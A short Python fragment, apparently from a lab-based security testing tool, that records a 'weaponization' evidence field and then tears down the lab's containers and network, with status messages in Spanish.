                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()
